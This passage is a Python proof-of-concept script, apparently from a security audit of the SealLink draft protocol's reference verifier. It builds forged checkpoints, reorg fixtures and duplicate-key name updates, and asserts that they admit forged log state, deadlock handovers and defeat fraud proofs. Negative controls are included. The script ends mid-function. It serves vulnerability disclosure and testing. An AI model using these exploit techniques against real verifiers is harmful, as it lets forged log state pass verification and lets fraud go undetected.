#!/usr/bin/env python3
"""
PoC 06 (HIGH H-04, H-05, H-06):
  - H-04 (D18-DEC-3): Honest RBF / 1-block reorg at non-power-of-2 seq wipes
    `checkpoints_peaks[]` to `[]` (admitting & persisting a forged `checkpoints_root`
    at seq+1), AND reorg jump-by-1 (`ex_head_orphaned=True, seq==max_seq+1`) skips ALL
    incremental `prev_checkpoint_id`, `cumulative_entries_count`, & `checkpoints_peaks[]` checks!
  - H-05 (D18-DEC-3): Unlimited stateful handovers (`> 64`) deadlock on any missed
    terminal window, AND `verify_log_fraud` fails on hybrid `predecessor_chain + journal`
    (`L8392`) and on stateful `rec_b_inclusion` (`L8547`).
  - H-06 (Residual H-07 & H-06 Cousin): Asymmetric `_step_budget` exhaustion via
    `ex_head=None` (`L8471`) & decoy `0x14` inputs, PLUS intermediate `WIRE_DUPLICATE`
    name update (`{"Link":{},"link":{...}}`) immunizing Mode 3 fraud!

Target: SealLink v1.0.0-draft.18 @ 4522c4baa63ca309034258e32f49db1fb4e2ef15
Exit 0 iff all exploits + negative controls reproduce cleanly.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h04_rbf_peaks_wipe_and_reorg_jump_by_1() -> None:
    eco = bd11._build_log_ecosystem("d18-h04")
    cp1_env, cp1_tx = eco["cp1_env"], eco["cp1_tx"]
    cp2_env, cp2_tx = eco["cp2_env"], eco["cp2_tx"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    lid = eco["log_id"]

    def mk_cp(prev_env, prev_tx, seq, leaves_prev, *, forged_cr=None, forged_prev_id=None, forged_cum=None, tag="tx"):
        pp = prev_env["payload"]
        prev_sid = sl.checkpoint_state_id(pp)
        leaves = leaves_prev + [sl.ckpt_leaf(seq - 1, prev_sid)]
        p = copy.deepcopy(pp)
        p["seq"] = seq
        p["prev_checkpoint_id"] = forged_prev_id if forged_prev_id is not None else prev_sid
        p["prev_log_outpoint"] = {"txid": prev_tx, "vout": 1}
        p["batch_count"] = 0
        p["batch_root"] = sl.EMPTY_BATCH_ROOT
        p["cumulative_entries_count"] = forged_cum if forged_cum is not None else pp["cumulative_entries_count"]
        p["checkpoints_root"] = forged_cr if forged_cr is not None else sl.rfc9162_mth(leaves).hex()
        env = sl.sign_envelope(p, [iss_sk])
        ca = sl.content_addr(env)
        txid = _h32(f"h04-{tag}-seq{seq}")
        return env, txid, leaves, ca

    def attach(ch_d, prev_tx, txid, ca, h, bh=None):
        ch_d["txs"][prev_tx]["outputs"]["1"]["spent_by_txid"] = txid
        f14 = sl.encode_opreturn(0x14, ca).hex()
        entry = {
            "confirmed_height": h,
            "inputs": [rm.make_policy_input(prev_tx, 1, seal_pol)],
            "opreturn_hex": f14,
            "outputs": {"0": {"script_pubkey_hex": f14}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
        }
        if bh is not None:
            entry["block_hash"] = bh
        ch_d["txs"][txid] = entry

    ch1 = copy.deepcopy(eco["chain_at_cp1"]); rm.normalize_chain_fixture(ch1)
    ch2 = copy.deepcopy(eco["chain_at_cp2"]); rm.normalize_chain_fixture(ch2)
    base_h = ch2["tip_height"]

    leaves_12 = [sl.ckpt_leaf(1, eco["cp1_sid"])]
    cp3_env, cp3_tx, leaves_123, cp3_ca = mk_cp(cp2_env, cp2_tx, 3, leaves_12)
    ch3 = copy.deepcopy(eco["chain_at_cp2"])
    attach(ch3, cp2_tx, cp3_tx, cp3_ca, base_h + 1)
    rm.sync_chain_tip(ch3, base_h + 10)
    rm.normalize_chain_fixture(ch3)

    cp4_env, cp4_tx, leaves_1234, cp4_ca = mk_cp(cp3_env, cp3_tx, 4, leaves_123)
    ch4 = copy.deepcopy(ch3)
    attach(ch4, cp3_tx, cp4_tx, cp4_ca, base_h + 11)
    rm.sync_chain_tip(ch4, base_h + 20)
    rm.normalize_chain_fixture(ch4)

    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    j_ctrl = sv.FencedJournal(journal_id=_h32("h04-jc"), chain_scope=("main", GENESIS_MAIN))
    j_rbf = sv.FencedJournal(journal_id=_h32("h04-jr"), chain_scope=("main", GENESIS_MAIN))
    j_jump = sv.FencedJournal(journal_id=_h32("h04-jj"), chain_scope=("main", GENESIS_MAIN))
    for e_i, t_i, c_i in [(cp1_env, cp1_tx, ch1), (cp2_env, cp2_tx, ch2), (cp3_env, cp3_tx, ch3), (cp4_env, cp4_tx, ch4)]:
        for jj in (j_ctrl, j_rbf, j_jump):
            assert v.verify_log_checkpoint(e_i, t_i, sv.ChainView(c_i), journal=jj).verdict == "ADMIT"

    peaks_before = len(j_rbf.log_heads[lid]["checkpoints_peaks"])
    assert peaks_before == 2

    # Negative Control: WITHOUT RBF, forged cp5 is caught and closed LOG_COMPROMISED!
    forged_root = _h32("FORGED-CR-OMITS-CP1-TO-CP4")
    ch5_ctrl = copy.deepcopy(ch4)
    cp5_c, cp5_c_tx, _, cp5_c_ca = mk_cp(cp4_env, cp4_tx, 5, leaves_1234, forged_cr=forged_root, tag="evil-c")
    attach(ch5_ctrl, cp4_tx, cp5_c_tx, cp5_c_ca, base_h + 21)
    rm.sync_chain_tip(ch5_ctrl, base_h + 30)
    rm.normalize_chain_fixture(ch5_ctrl)
    r_ctrl = v.verify_log_checkpoint(cp5_c, cp5_c_tx, sv.ChainView(ch5_ctrl), journal=j_ctrl)

    # EXPLOIT 4A: Honest RBF of cp4 wipes checkpoints_peaks[] -> forged cp5 ADMITTED & persisted as peak!
    ch4_rbf = copy.deepcopy(ch3)
    cp4_rbf_tx = _h32("h04-cp4-rbf")
    new_bh4 = _h32("h04-reorg-bh4")
    attach(ch4_rbf, cp3_tx, cp4_rbf_tx, cp4_ca, base_h + 11, bh=new_bh4)
    for b in [k for k, hh in list(ch4_rbf["blocks"].items()) if hh == base_h + 11]:
        ch4_rbf["blocks"].pop(b)
    ch4_rbf["blocks"][new_bh4] = base_h + 11
    rm.sync_chain_tip(ch4_rbf, base_h + 20)
    rm.normalize_chain_fixture(ch4_rbf)

    r_rbf4 = v.verify_log_checkpoint(cp4_env, cp4_rbf_tx, sv.ChainView(ch4_rbf), journal=j_rbf)
    peaks_after_rbf = list(j_rbf.log_heads[lid]["checkpoints_peaks"])

    ch5_rbf = copy.deepcopy(ch4_rbf)
    cp5_e, cp5_e_tx, _, cp5_e_ca = mk_cp(cp4_env, cp4_rbf_tx, 5, leaves_1234, forged_cr=forged_root, tag="evil-r")
    attach(ch5_rbf, cp4_rbf_tx, cp5_e_tx, cp5_e_ca, base_h + 21)
    rm.sync_chain_tip(ch5_rbf, base_h + 30)
    rm.normalize_chain_fixture(ch5_rbf)
    r_exp_4a = v.verify_log_checkpoint(cp5_e, cp5_e_tx, sv.ChainView(ch5_rbf), journal=j_rbf)
    peaks_after_evil5 = list(j_rbf.log_heads[lid]["checkpoints_peaks"])

    # EXPLOIT 4B: Reorg jump-by-1 (ex_head_orphaned=True, seq == max_seq+1) skips prev_checkpoint_id,
    # cumulative_entries_count, AND checkpoints_peaks[]!
    cp4_sid = sl.checkpoint_state_id(cp4_env["payload"])
    forged_leaves_j = [
        sl.ckpt_leaf(1, _h32("GARBAGE-1")),
        sl.ckpt_leaf(2, _h32("GARBAGE-2")),
        sl.ckpt_leaf(3, _h32("GARBAGE-3")),
        sl.ckpt_leaf(4, cp4_sid),
    ]
    forged_cr_j = sl.rfc9162_mth(forged_leaves_j).hex()
    cp4_in_forged = sl.rfc9162_inclusion_proof(forged_leaves_j, 3)
    cp5_j, cp5_j_tx, _, cp5_j_ca = mk_cp(
        cp4_env, cp4_rbf_tx, 5, leaves_1234,
        forged_cr=forged_cr_j, forged_prev_id=_h32("WRONG-PREV-ID"), forged_cum=999999, tag="evil-j"
    )
    ch5_jump = copy.deepcopy(ch4_rbf)
    attach(ch5_jump, cp4_rbf_tx, cp5_j_tx, cp5_j_ca, base_h + 21)
    rm.sync_chain_tip(ch5_jump, base_h + 30)
    rm.normalize_chain_fixture(ch5_jump)
    r_exp_4b = v.verify_log_checkpoint(
        cp5_j, cp5_j_tx, sv.ChainView(ch5_jump),
        reorg_prev_checkpoint=cp4_env, reorg_prev_checkpoint_txid=cp4_rbf_tx,
        reorg_prev_checkpoints_proof=cp4_in_forged,
        journal=j_jump,
    )

    print("[H-04 - D18-DEC-3 RBF Wipes checkpoints_peaks[] & Reorg Jump-By-1 Bypasses All Incremental Checks]")
    print(f"  Control (no RBF, forged cp5):        verdict={r_ctrl.verdict}/{r_ctrl.refusal_code}")
    print(f"  EXPLOIT 4A (post-RBF forged cp5):    peaks {peaks_before}->{len(peaks_after_rbf)}, cp5={r_exp_4a.verdict}, persisted_forged_peak={peaks_after_evil5 == [forged_root]}")
    print(f"  EXPLOIT 4B (reorg jump-by-1):        verdict={r_exp_4b.verdict}, persisted_cum={j_jump.log_heads[lid]['cumulative_entries_count']}")

    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "LOG_COMPROMISED"
    assert r_rbf4.verdict == "ADMIT" and peaks_after_rbf == []
    assert r_exp_4a.verdict == "ADMIT" and peaks_after_evil5 == [forged_root]
    assert r_exp_4b.verdict == "ADMIT" and j_jump.log_heads[lid]["cumulative_entries_count"] == 999999


def attack_h05_stateful_handover_deadlock_and_fraud_break() -> None:
    """
    Reproduces:
      5A: Missed single terminal window L_0_term -> L_1 -> L_2 permanently breaks stateful handover (`L7576-7589`).
      5B: L_66 hybrid `predecessor_chain=[L_65] + journal(L_0..L_64)` ADMITS in verify_log_checkpoint
          but REFUSES CHAIN_FRAME_INVALID in verify_log_fraud (`L8392`: `journal=journal if pred_chain_f is None else None`).
    """
    eco = bd11._build_log_ecosystem("d18-h05")
    ch = copy.deepcopy(eco["chain_at_cp2"])
    iss_pin = eco["cp1_env"]["payload"]["issuer"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    base_h = ch["tip_height"]

    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    j = sv.FencedJournal(journal_id=_h32("h05-j"), chain_scope=("main", GENESIS_MAIN))

    # Populate 65 persisted terminal handovers L_0..L_64
    prev_lid = None
    prev_tx = _h32("h05-gen-0")
    for i in range(65):
        gen_i = {"txid": prev_tx, "vout": 1}
        lid_i = sl.compute_log_id(
            "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen_i,
            predecessor_log_id=prev_lid, predecessor_terminal_denials_root=(sl.SMT_EMPTY_ROOT if prev_lid else None),
        )
        t_i = _h32(f"h05-term-{i}")
        lh = {
            "block_hash": _h32(f"h05-blk-{i}"), "checkpoint_id": _h32(f"h05-ca-{i}"),
            "checkpoint_object_id": _h32(f"h05-oid-{i}"), "checkpoint_state_id": _h32(f"h05-sid-{i}"),
            "checkpoint_txid": t_i, "checkpoints_peaks": [], "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
            "confirmed_height": 749000 + i, "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
            "handover_next_outpoint": {"txid": t_i, "vout": 1}, "handover_next_policy": seal_pol,
            "issuer_name": iss_pin["name"], "issuer_registration": copy.deepcopy(iss_pin["registration"]),
            "log_id": lid_i, "max_seq": 1, "role": "notary", "terminal": True,
        }
        if prev_lid is not None:
            lh["predecessor_log_id"] = prev_lid
        j.append("log-head", lh)
        prev_lid, prev_tx = lid_i, t_i

    lid64, term64_tx = prev_lid, prev_tx
    ch["txs"][term64_tx] = {
        "confirmed_height": base_h - 10,
        "inputs": [rm.make_policy_input(_h32("h05-t64-in"), 0, seal_pol)],
        "opreturn_hex": sl.encode_opreturn(0x14, _h32("h05-ca-64")).hex(),
        "outputs": {
            "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, _h32("h05-ca-64")).hex()},
            "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000},
        },
    }

    # L_65 (terminal=True) -> L_66 (cp66_1 -> cp66_2 with forged checkpoints_root, AND cp66_term -> L_67!)
    gen65 = {"txid": term64_tx, "vout": 1}
    lid65 = sl.compute_log_id("main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen65, predecessor_log_id=lid64, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    cp65_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen65, "handover_next_policy": seal_pol, "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": lid65, "network": "main", "predecessor_log_id": lid64,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": gen65,
        "role": "notary", "seq": 1, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    cp65_env = sl.sign_envelope(cp65_p, [iss_sk])
    cp65_tx = _h32("h05-cp65-tx")
    f65 = sl.encode_opreturn(0x14, sl.content_addr(cp65_env)).hex()
    ch["txs"][term64_tx]["outputs"]["1"]["spent_by_txid"] = cp65_tx
    ch["txs"][cp65_tx] = {
        "confirmed_height": base_h - 5, "inputs": [rm.make_policy_input(term64_tx, 1, seal_pol)],
        "opreturn_hex": f65, "outputs": {"0": {"script_pubkey_hex": f65}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    ch_at_65 = copy.deepcopy(ch)
    rm.sync_chain_tip(ch_at_65, base_h + 10)
    rm.normalize_chain_fixture(ch_at_65)

    gen66 = {"txid": cp65_tx, "vout": 1}
    lid66 = sl.compute_log_id("main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen66, predecessor_log_id=lid65, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    cp66_1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen66, "issuer": iss_pin, "log_id": lid66, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1, "predecessor_log_id": lid65,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": gen66,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp66_1_env = sl.sign_envelope(cp66_1_p, [iss_sk])
    cp66_1_tx = _h32("h05-cp66-1-tx")
    f66_1 = sl.encode_opreturn(0x14, sl.content_addr(cp66_1_env)).hex()
    ch["txs"][cp65_tx]["outputs"]["1"]["spent_by_txid"] = cp66_1_tx
    ch["txs"][cp66_1_tx] = {
        "confirmed_height": base_h - 3, "inputs": [rm.make_policy_input(cp65_tx, 1, seal_pol)],
        "opreturn_hex": f66_1, "outputs": {"0": {"script_pubkey_hex": f66_1}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }

    cp66_2_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": _h32("BLATANT-FORGED-CR"),
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen66, "issuer": iss_pin, "log_id": lid66, "network": "main",
        "handover_next_policy": seal_pol, "handover_next_vout": 1, "predecessor_log_id": lid65,
        "prev_checkpoint_id": sl.checkpoint_state_id(cp66_1_p), "prev_log_outpoint": {"txid": cp66_1_tx, "vout": 1},
        "role": "notary", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    cp66_2_env = sl.sign_envelope(cp66_2_p, [iss_sk])
    cp66_2_tx = _h32("h05-cp66-2-tx")
    f66_2 = sl.encode_opreturn(0x14, sl.content_addr(cp66_2_env)).hex()
    ch["txs"][cp66_1_tx]["outputs"]["1"]["spent_by_txid"] = cp66_2_tx
    ch["txs"][cp66_2_tx] = {
        "confirmed_height": base_h - 1, "inputs": [rm.make_policy_input(cp66_1_tx, 1, seal_pol)],
        "opreturn_hex": f66_2, "outputs": {"0": {"script_pubkey_hex": f66_2}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    ch_at_66 = copy.deepcopy(ch)
    rm.sync_chain_tip(ch_at_66, base_h + 10)
    rm.normalize_chain_fixture(ch_at_66)
    chv66 = sv.ChainView(ch_at_66)

    # 5A: Missed terminal L_65 window -> verifier verifies L_66 with pred=[L_65] (ADMIT, persists L_66 terminal, NOT L_65!),
    # then L_67 (spending L_66:1) FAILS statefully (`predecessor_chain=None`) because L_65 is absent from journal.log_heads!
    j_deadlock = copy.deepcopy(j)
    r_admit66 = v.verify_log_checkpoint(
        cp66_2_env, cp66_2_tx, chv66,
        predecessor_chain=[{"checkpoint": cp65_env, "checkpoint_txid": cp65_tx}],
        journal=j_deadlock,
    )
    assert r_admit66.verdict == "ADMIT" and lid66 in j_deadlock.log_heads and lid65 not in j_deadlock.log_heads

    gen67 = {"txid": cp66_2_tx, "vout": 1}
    lid67 = sl.compute_log_id("main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"], gen67, predecessor_log_id=lid66, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT)
    cp67_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT, "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": gen67, "issuer": iss_pin, "log_id": lid67, "network": "main",
        "next_log_policy": seal_pol, "next_log_vout": 1, "predecessor_log_id": lid66,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT, "prev_log_outpoint": gen67,
        "role": "notary", "seq": 1, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp67_env = sl.sign_envelope(cp67_p, [iss_sk])
    cp67_tx = _h32("h05-cp67-tx")
    f67 = sl.encode_opreturn(0x14, sl.content_addr(cp67_env)).hex()
    ch67 = copy.deepcopy(ch)
    ch67["txs"][cp66_2_tx]["outputs"]["1"]["spent_by_txid"] = cp67_tx
    ch67["txs"][cp67_tx] = {
        "confirmed_height": base_h + 1, "inputs": [rm.make_policy_input(cp66_2_tx, 1, seal_pol)],
        "opreturn_hex": f67, "outputs": {"0": {"script_pubkey_hex": f67}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch67, base_h + 15)
    rm.normalize_chain_fixture(ch67)
    r_deadlock67 = v.verify_log_checkpoint(cp67_env, cp67_tx, sv.ChainView(ch67), journal=j_deadlock)

    # 5B: Hybrid verify_log_fraud on L_66 with pred=[L_65] + journal(L_0..L_64) REFUSES CHAIN_FRAME_INVALID!
    fraud_66 = {
        "cp_next": cp66_2_env, "cp_next_txid": cp66_2_tx,
        "cp_prev": cp66_1_env, "cp_prev_txid": cp66_1_tx,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": gen66,
        "log_id": lid66, "network": "main", "peaks": [],
        "predecessor_chain": [{"checkpoint": cp65_env, "checkpoint_txid": cp65_tx}],
        "predecessor_log_id": lid65, "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_fr_hybrid = v.verify_log_fraud(fraud_66, chv66, journal=copy.deepcopy(j))

    # Control: if L_65 HAD been persisted first, fraud without pred_chain ADMITS!
    j_with65 = copy.deepcopy(j)
    assert v.verify_log_checkpoint(cp65_env, cp65_tx, sv.ChainView(ch_at_65), journal=j_with65).verdict == "ADMIT"
    fraud_66_np = {k: val for k, val in fraud_66.items() if k != "predecessor_chain"}
    r_fr_ctrl = v.verify_log_fraud(fraud_66_np, chv66, journal=j_with65)

    print("[H-05 - D18-DEC-3 Stateful 65th+ Handover Deadlock & Hybrid Fraud Immunization]")
    print(f"  5A L_66 ADMIT (missed L_65 term):   lid65_in_journal={lid65 in j_deadlock.log_heads}, L_67 stateful -> {r_deadlock67.verdict}/{r_deadlock67.refusal_code}")
    print(f"  5B Control (L_65 persisted):        verify_log_fraud={r_fr_ctrl.verdict}")
    print(f"  5B EXPLOIT (hybrid pred+journal):   verify_log_fraud={r_fr_hybrid.verdict}/{r_fr_hybrid.refusal_code}")

    assert r_deadlock67.verdict == "REFUSE" and r_deadlock67.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_fr_ctrl.verdict == "ADMIT"
    assert r_fr_hybrid.verdict == "REFUSE" and r_fr_hybrid.refusal_code == "CHAIN_FRAME_INVALID"


def attack_h06_step_budget_ex_head_and_wire_duplicate_fraud_immunity() -> None:
    """
    Reproduces:
      6A (Residual H-07): Stateful verifier with max_total_0x14_steps=4 ADMITS cp_1..cp_6 sequentially
          (1 step each via ex_head), yet verify_log_fraud on cp_5 -> cp_6 REFUSES CHAIN_FRAME_INVALID
          because `_auth_cp` hardcodes `ex_head=None` (`L8471`)!
      6B (Residual H-06 Cousin): Intermediate `{"Link":{},"link":{...}}` update between cp_a and cp_b
          causes `_check_rec_sig_window` to return `WIRE_DUPLICATE` (omitted from `_CONCLUSIVE_FRAUD_SIG_ERRS`!),
          immunizing Mode 3 forged-record fraud while cp_b returns ADMIT!
    """
    eco = bd11._build_log_ecosystem("d18-h06")
    cp1_env, cp1_tx = eco["cp1_env"], eco["cp1_tx"]
    iss_sk = eco["iss_role"]["sk"]
    seal_pol = eco["seal_pol"]
    seal_spk = rm._spk_hex(seal_pol)
    lid = eco["log_id"]

    # --- 6A: Asymmetric _step_budget via ex_head=None in verify_log_fraud ---
    v_small = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES, max_total_0x14_steps=4)
    j_s = sv.FencedJournal(journal_id=_h32("h06-js"), chain_scope=("main", GENESIS_MAIN))
    ch_cur = copy.deepcopy(eco["chain_at_cp1"])
    rm.normalize_chain_fixture(ch_cur)
    assert v_small.verify_log_checkpoint(cp1_env, cp1_tx, sv.ChainView(ch_cur), journal=j_s).verdict == "ADMIT"

    prev_env, prev_tx = cp1_env, cp1_tx
    leaves = []
    h_cur = ch_cur["tip_height"]
    cp5_env = cp5_tx = cp6_env = cp6_tx = None
    for seq in range(2, 7):
        pp = prev_env["payload"]
        prev_sid = sl.checkpoint_state_id(pp)
        leaves.append(sl.ckpt_leaf(seq - 1, prev_sid))
        p = copy.deepcopy(pp)
        p["seq"] = seq
        p["prev_checkpoint_id"] = prev_sid
        p["prev_log_outpoint"] = {"txid": prev_tx, "vout": 1}
        p["batch_count"] = 0
        p["batch_root"] = sl.EMPTY_BATCH_ROOT
        # On seq=6, forge prev_checkpoint_id -> blatant Mode 4 fraud!
        if seq == 6:
            p["prev_checkpoint_id"] = _h32("FORGED-PREV-CP-ID")
        p["checkpoints_root"] = sl.rfc9162_mth(leaves).hex()
        env = sl.sign_envelope(p, [iss_sk])
        txid = _h32(f"h06-cp-{seq}")
        f14 = sl.encode_opreturn(0x14, sl.content_addr(env)).hex()
        ch_cur["txs"][prev_tx]["outputs"]["1"]["spent_by_txid"] = txid
        ch_cur["txs"][txid] = {
            "confirmed_height": h_cur + 1,
            "inputs": [rm.make_policy_input(prev_tx, 1, seal_pol)],
            "opreturn_hex": f14,
            "outputs": {"0": {"script_pubkey_hex": f14}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
        }
        h_cur += 10
        rm.sync_chain_tip(ch_cur, h_cur)
        rm.normalize_chain_fixture(ch_cur)
        if seq <= 5:
            assert v_small.verify_log_checkpoint(env, txid, sv.ChainView(ch_cur), journal=j_s).verdict == "ADMIT"
        if seq == 5:
            cp5_env, cp5_tx = env, txid
        if seq == 6:
            cp6_env, cp6_tx = env, txid
        prev_env, prev_tx = env, txid

    # Verify cp_6 is admitted statefully with a fresh verifier or cp_5 was admitted at budget=4 (1 step!)
    fraud_6a = {
        "cp_next": cp6_env, "cp_next_txid": cp6_tx,
        "cp_prev": cp5_env, "cp_prev_txid": cp5_tx,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "log_id": lid, "network": "main", "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_ctrl_6a = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES, max_total_0x14_steps=64).verify_log_fraud(
        fraud_6a, sv.ChainView(ch_cur), journal=copy.deepcopy(j_s)
    )
    r_exp_6a = v_small.verify_log_fraud(fraud_6a, sv.ChainView(ch_cur), journal=copy.deepcopy(j_s))

    # --- 6B: Intermediate WIRE_DUPLICATE update immunizes Mode 3 forged-signature fraud ---
    ch_6b = copy.deepcopy(eco["chain_at_cp1"])
    iss_name = eco["iss_name"]
    iss_nrec = ch_6b["names"][iss_name]
    last_u = iss_nrec["updates"][-1]
    iss_pol = last_u["owner_policy"]
    iss_spk = bytes.fromhex(rm._spk_hex(iss_pol))
    notary_xonly = eco["iss_role"]["xonly"]
    h_cp1 = ch_6b["txs"][cp1_tx]["confirmed_height"]

    # Insert u_poison with {"Link":{},"link":{"notary":...}} at h_cp1+2, then clean u_restore at h_cp1+3!
    u_poison_tx = _h32("h06-u-poison-wire-dup")
    u_clean_tx = _h32("h06-u-clean-restore")
    iss_nrec["updates"].append({
        "confirmed_height": h_cp1 + 2, "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", iss_spk, name=iss_name.encode(), value=sl.jcs_encode({"Link": {}, "link": {"notary": notary_xonly}})).hex(),
        "owner_policy": iss_pol,
        "prev_input": {"sighash_bytes": [1], "txid": last_u["txid"], "vout": 0, "witness_policy": iss_pol},
        "txid": u_poison_tx, "vout": 0,
    })
    iss_nrec["updates"].append({
        "confirmed_height": h_cp1 + 3, "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", iss_spk, name=iss_name.encode(), value=sl.jcs_encode({"link": {"notary": notary_xonly}})).hex(),
        "owner_policy": iss_pol,
        "prev_input": {"sighash_bytes": [1], "txid": u_poison_tx, "vout": 0, "witness_policy": iss_pol},
        "txid": u_clean_tx, "vout": 0,
    })

    # Dishonest cp_2 at h_cp1+5 commits a FORGED revocation signed by random key K_fake!
    fake_sk = sl.sha256(b"h06-random-attacker-key")
    forged_rec_p = copy.deepcopy(eco["rev1_env"]["payload"])
    forged_rec_env = sl.sign_envelope(forged_rec_p, [fake_sk])
    forged_rec_ca = sl.content_addr(forged_rec_env)
    smt_forged = {eco["denial_key"]: forged_rec_ca}
    cp2_f_p = copy.deepcopy(cp1_env["payload"])
    cp2_f_p["seq"] = 2
    cp2_f_p["prev_checkpoint_id"] = eco["cp1_sid"]
    cp2_f_p["prev_log_outpoint"] = {"txid": cp1_tx, "vout": 1}
    cp2_f_p["batch_count"] = 0
    cp2_f_p["batch_root"] = sl.EMPTY_BATCH_ROOT
    cp2_f_p["denials_root"] = sl.smt_root(smt_forged)
    cp2_f_p["checkpoints_root"] = sl.ckpt_leaf(1, eco["cp1_sid"]).hex()
    cp2_f_env = sl.sign_envelope(cp2_f_p, [iss_sk])
    cp2_f_tx = _h32("h06-cp2-forged-rec")
    f2_b = sl.encode_opreturn(0x14, sl.content_addr(cp2_f_env)).hex()
    ch_6b["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_f_tx
    ch_6b["txs"][cp2_f_tx] = {
        "confirmed_height": h_cp1 + 5,
        "inputs": [rm.make_policy_input(cp1_tx, 1, seal_pol)],
        "opreturn_hex": f2_b,
        "outputs": {"0": {"script_pubkey_hex": f2_b}, "1": {"script_pubkey_hex": seal_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_6b, h_cp1 + 15)
    rm.normalize_chain_fixture(ch_6b)

    v_norm = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES)
    r_cp2_6b = v_norm.verify_log_checkpoint(cp2_f_env, cp2_f_tx, sv.ChainView(ch_6b))
    fraud_6b = {
        "checkpoints_proof": {"leaf_index": 0, "tree_size": 1, "hashes": []},
        "cp_a": cp1_env, "cp_a_txid": cp1_tx,
        "cp_b": cp2_f_env, "cp_b_txid": cp2_f_tx,
        "fraud_mode": "illegal_reversion",
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "log_id": lid, "network": "main",
        "rec_b": forged_rec_env,
        "role": "notary",
        "smt_proof_a": sl.smt_prove({}, eco["denial_key"]),
        "smt_proof_b": sl.smt_prove(smt_forged, eco["denial_key"]),
        "type": "seallink-log-fraud/1",
    }
    j_6b = sv.FencedJournal(journal_id=_h32("h06-j6b"), chain_scope=("main", GENESIS_MAIN))
    r_fr_6b = v_norm.verify_log_fraud(fraud_6b, sv.ChainView(ch_6b), journal=j_6b)

    # Control: WITHOUT u_poison, the EXACT same Mode 3 fraud proof ADMITS and closes LOG_COMPROMISED!
    ch_6b_ctrl = copy.deepcopy(ch_6b)
    ch_6b_ctrl["names"][iss_name]["updates"] = ch_6b_ctrl["names"][iss_name]["updates"][:-2]
    rm.normalize_chain_fixture(ch_6b_ctrl)
